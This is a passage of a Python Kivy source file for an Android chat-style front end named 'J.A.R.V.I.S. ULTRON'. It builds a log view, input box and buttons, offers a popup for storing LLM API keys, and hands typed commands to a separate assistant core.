    def __init__(self, app):
        self.app = app
        self.online = False
        self.pm = None
        self.cb = {}
        self.pie = Pie()
        self.root = None
        self.modo_actual = "idle"

    def texto(self, t):
        self.app.escribe(str(t))

    def modo(self, m):
        self.modo_actual = m

    def _limpia(self):
        self.app.limpia()

    def tema(self):
        pass

    def recarga_logo(self):
        return ""

    def _cierra(self):
        pass


class Root(BoxLayout):
    def __init__(self, **k):
        super().__init__(orientation="vertical", **k)
        self.hud = Hud(self)
        self.jarvis = None
        self.lineas = []

        cab = BoxLayout(size_hint_y=None, height=dp(36), padding=(dp(8), 0))
        cab.add_widget(Label(text="[b]J.A.R.V.I.S. ULTRON[/b]", markup=True,
                             font_size=dp(14)))
        self.est = Label(text="OFFLINE", font_size=dp(10), halign="right",
                         color=(1, .23, .32, 1))
        cab.add_widget(self.est)
        self.add_widget(cab)

        self.sv = ScrollView()
        self.log = Label(text="", font_size=dp(11), size_hint_y=None, halign="left",
                         valign="top", text_size=(Window.width - dp(16), None))
        self.log.bind(texture_size=lambda i, v: setattr(i, "height", v[1]))
        self.sv.add_widget(self.log)
        self.add_widget(self.sv)

        ch = BoxLayout(size_hint_y=None, height=dp(32), spacing=dp(2))
        for c in CHIPS:
            b = Button(text=c, font_size=dp(9), background_color=(.14, .16, .2, 1))
            b.bind(on_release=lambda i, t=c: self.enviar(t))
            ch.add_widget(b)
        self.add_widget(ch)

        f = BoxLayout(size_hint_y=None, height=dp(46), spacing=dp(4), padding=(dp(4), 0))
        self.ent = TextInput(multiline=False, font_size=dp(13),
                             background_color=(.04, .05, .07, 1),
                             foreground_color=(1, 1, 1, 1))
        self.ent.bind(on_text_validate=lambda i: self.enviar(i.text))
        f.add_widget(self.ent)
        b = Button(text="ENVIAR", size_hint_x=None, width=dp(76),
                   background_color=(.17, 1, .53, 1), color=(0, 0, 0, 1))
        b.bind(on_release=lambda i: self.enviar(self.ent.text))
        f.add_widget(b)
        self.add_widget(f)

        f2 = BoxLayout(size_hint_y=None, height=dp(34), spacing=dp(4), padding=(dp(4), 0))
        for t, c, fn in (("ABORTAR", (.42, .07, .1, 1), self.abortar),
                         ("LIMPIAR", (.1, .12, .16, 1), self.limpia),
                         ("CLAVES", (.14, .16, .2, 1), self.popup_claves),
                         ("SALIR", (.17, 1, .53, 1), self.salir)):
            x = Button(text=t, font_size=dp(10), background_color=c)
            x.bind(on_release=lambda i, f_=fn: f_())
            f2.add_widget(x)
        self.add_widget(f2)

    def escribe(self, t):
        Clock.schedule_once(lambda dt: self._pon(t), 0)

    def _pon(self, t):
        self.lineas.extend(str(t).splitlines() or [""])
        if len(self.lineas) > 1200:
            self.lineas = self.lineas[-900:]
        self.log.text = "\n".join(self.lineas)
        self.sv.scroll_y = 0

    def limpia(self):
        self.lineas = []
        self.log.text = ""

    def salir(self):
        App.get_running_app().stop()

    def enviar(self, t):
        t = (t or "").strip()
        if not t:
            return
        self.ent.text = ""
        self.escribe("> " + t)
        if t.lower().startswith("clave "):
            p = t.split(None, 2)
            if len(p) >= 3:
                ultron.conf_set("k_" + p[1], p[2])
                self.escribe(p[1] + " guardada")
            else:
                self.escribe("uso: clave VAR valor")
            return
        if t.lower() == "claves":
            self.popup_claves()
            return
        if not self.jarvis:
            self.escribe("nucleo aun arrancando")
            return
        threading.Thread(target=self._run, args=(t,), daemon=True).start()

    def _run(self, t):
        try:
            self.jarvis.procesar(t)
        except Exception as e:
            self.escribe("ERROR: " + str(e))

    def abortar(self):
        if self.jarvis:
            self.jarvis.abortar()
        self.escribe("[!] abortado")

    def popup_claves(self):
        caja = BoxLayout(orientation="vertical", spacing=dp(6), padding=dp(8))
        campos = {}
        for k in CLAVES:
            caja.add_widget(Label(text=k, font_size=dp(10), size_hint_y=None,
                                  height=dp(18)))
            e = TextInput(text=ultron.conf_get("k_" + k, ""), multiline=False,
                          password=True, font_size=dp(11), size_hint_y=None, height=dp(34))
            campos[k] = e
            caja.add_widget(e)
        bt = BoxLayout(size_hint_y=None, height=dp(40), spacing=dp(6))
        pop = Popup(title="Claves de motor", content=caja, size_hint=(.95, .9))

        def guardar(_):
            for k, e in campos.items():
                ultron.conf_set("k_" + k, e.text.strip())
            self.escribe("claves guardadas; usa 'estado'")
            pop.dismiss()

        bt.add_widget(Button(text="GUARDAR", on_release=guardar))
        bt.add_widget(Button(text="CERRAR", on_release=lambda i: pop.dismiss()))
        caja.add_widget(bt)
        pop.open()


class Ultron(App):
    def build(self):
        self.title = "JARVIS ULTRON"
        self.ui = Root()
        return self.ui

    def on_start(self):
        threading.Thread(target=self._boot, daemon=True).start()

    def on_pause(self):
        return True

    def on_resume(self):
        pass

    def _boot(self):
        ui = self.ui
        ui.hud.texto(ultron.APP + " v" + ultron.__version__ + " en Android")
        try:
            ui.jarvis = ultron.Jarvis(ui.hud, ultron.Speaker())
            ui.jarvis.boot()
            ui.hud.online = True
            Clock.schedule_once(lambda dt: setattr(ui.est, "text", "ONLINE"), 0)
            Clock.schedule_once(
                lambda dt: setattr(ui.est, "color", (.17, 1, .53, 1)), 0)
            ui.hud.texto("'diag' para estado. 'claves' para motores LLM.")
        except Exception as e:
            ui.hud.texto("FALLO DE ARRANQUE: " + str(e))


if __name__ == "__main__":
    Ultron().run()
    